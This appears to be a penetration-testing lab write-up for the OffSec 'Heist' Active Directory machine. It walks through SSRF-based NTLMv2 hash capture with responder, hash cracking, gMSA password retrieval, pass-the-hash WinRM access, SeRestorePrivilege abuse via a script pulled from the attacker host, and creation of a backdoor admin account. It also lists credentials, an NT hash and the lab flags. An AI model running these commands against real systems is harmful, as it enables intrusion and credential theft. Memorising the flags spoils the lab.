# Lab Report - Heist


# Overview 
---
- **Difficulty**: Hard
- **Community Rating**: Very Hard
- **Platform**: Windows  - AD
- **Link**: https://portal.offsec.com/machine/heist-27692/overview/details

## Resolution Summary 
---
A web application on port 80 allows for outbound connection attempts, which we exploited to catch the NTLMv2 hash of the `enox` user using `responder`. Afterwards, we abused `ReadGMSAPassword` over `svc_apache$` computer account to retrieve its NT hash and gain a WinRM session as that user. Next, we noticed that `svc_apache$` had `SeRestorePrivilege` enabled, allowing us to achieve SYSTEM command execution and compromise the domain by creating and adding a new (compromised) user to the administrators' group.

# Information Gathering 
---
- First of all, we ran en Nmap scan in order to discover available services on the target. We noticed that a web application was available on port 8080: 
```bash
sudo nmap 192.168.237.165 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- The web application seemed to browse to URL we provided. We first tested the feature by accessing the machines own website, and it seemed to work as it was fetching the same web page: 
```bash
http://192.168.237.165:8080/?url=http%3A%2F%2F127.0.0.1%3A8080
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- Next, we tested for outbound connectivity. We set up a listener on our device: 
```bash
nc -lnvp 8000
```

- We attempted to send an HTTP request to our machine via the web application, and we successfully confirmed outbound connectivity: 
```bash
http://192.168.237.165:8080/?url=http%3A%2F%2F192.168.45.201%3A8000
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Having confirmed that, we started an HTTP listener in order to catch any NTLMv2 hash: 
```bash
sudo responder -I tun0 -A
```

- Afterwards, we accessed our own web application (started by `responder`) and caught the NTLMv2 hash of the `enox` user: 
```bash
http://192.168.237.165:8080/?url=http%3A%2F%2F192.168.45.201%3A80
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- After saving the NTLMv2 hash in a file, we cracked it and recovered the cleartext password of the `enox` user: 
```bash
hashcat -m 5600 hash.txt ~/Downloads/rockyou.txt
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Following that, we validated the credentials and confirmed our access to the AD domain: 
```bash
nxc smb 192.168.237.165 -u enox -p 'california'
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Next, we collected Bloodhound data in order to reveal attack paths that would allow us to further our access in the domain: 
```bash
nxc ldap 192.168.237.165 -u enox -p 'california' --bloodhound --collection all --dns-server 192.168.237.165
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- We discovered the following exploitation chain that can be used to retrieve the NT hash of the `svc_apache$` computer account:
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- We proceeded to retrieve the GMSA attribute of the `svc_apache$` computer account: 
```bash
bloodyad -H 192.168.237.165 -d heist.offsec -u enox -p 'california' msldap gmsa
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Moreover, `svc_apache$` was also a member of the `Remote Management Users` group, which allowed us to gain a shell session on the target: 
```bash
evil-winrm -i 192.168.237.165 -u 'svc_apache$' -H 'cc0e1815a48048d03dc4b9f2251935e1'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- We noticed that `svc_apache$` has `SeRestorePrivilege`, which could be abused to gain SYSTEM privileges: 
```powershell
whoami /priv
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- We used the following [script](https://github.com/0x4D-5A/Invoke-SeRestoreAbuse) to execute SYSTEM commands on the target.
- After downloading it on our attacking machine, we served it using a python HTTP server: 
```bash
python3 -m http.server 80
```

- Then we downloaded it on the target: 
```powershell
invoke-webrequest http://192.168.45.201/Invoke-SeRestoreAbuse.ps1 -usebasicparsing -outfile C:\Users\svc_apache$\Desktop\Invoke-SeRestoreAbuse.ps1
```

- Afterwards, we executed the script and confirmed that we could execute commands as SYSTEM: 
```powershell
import-module .\Invoke-SeRestoreAbuse.ps1
Invoke-SeRestoreAbuse -command 'cmd /c powershell -c "whoami > C:\tmp.txt"'
cat C:\tmp.txt
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Therefore, we created a new user and added him to the local administrators group: 
```powershell
Invoke-SeRestoreAbuse -command 'cmd /c net user hacker Password123! /add'
Invoke-SeRestoreAbuse -command 'cmd /c net localgroup administrators hacker /add'
net localgroup administrators
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- Finally, we gain an admin WinRM session as `hacker` and retrieved the flags: 
```bash
evil-winrm -i 192.168.237.165 -u hacker -p 'Password123!'
cat C:\Users\enox\Desktop\local.txt; cat C:\Users\Administrator\Desktop\proof.txt;whoami; ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


# Trophy 
---
**local.txt → `38732a080fcf766d97590e670a242e89`**  

**proof.txt → `653875dcef9587d0c0bf79a4da31a7bb`**
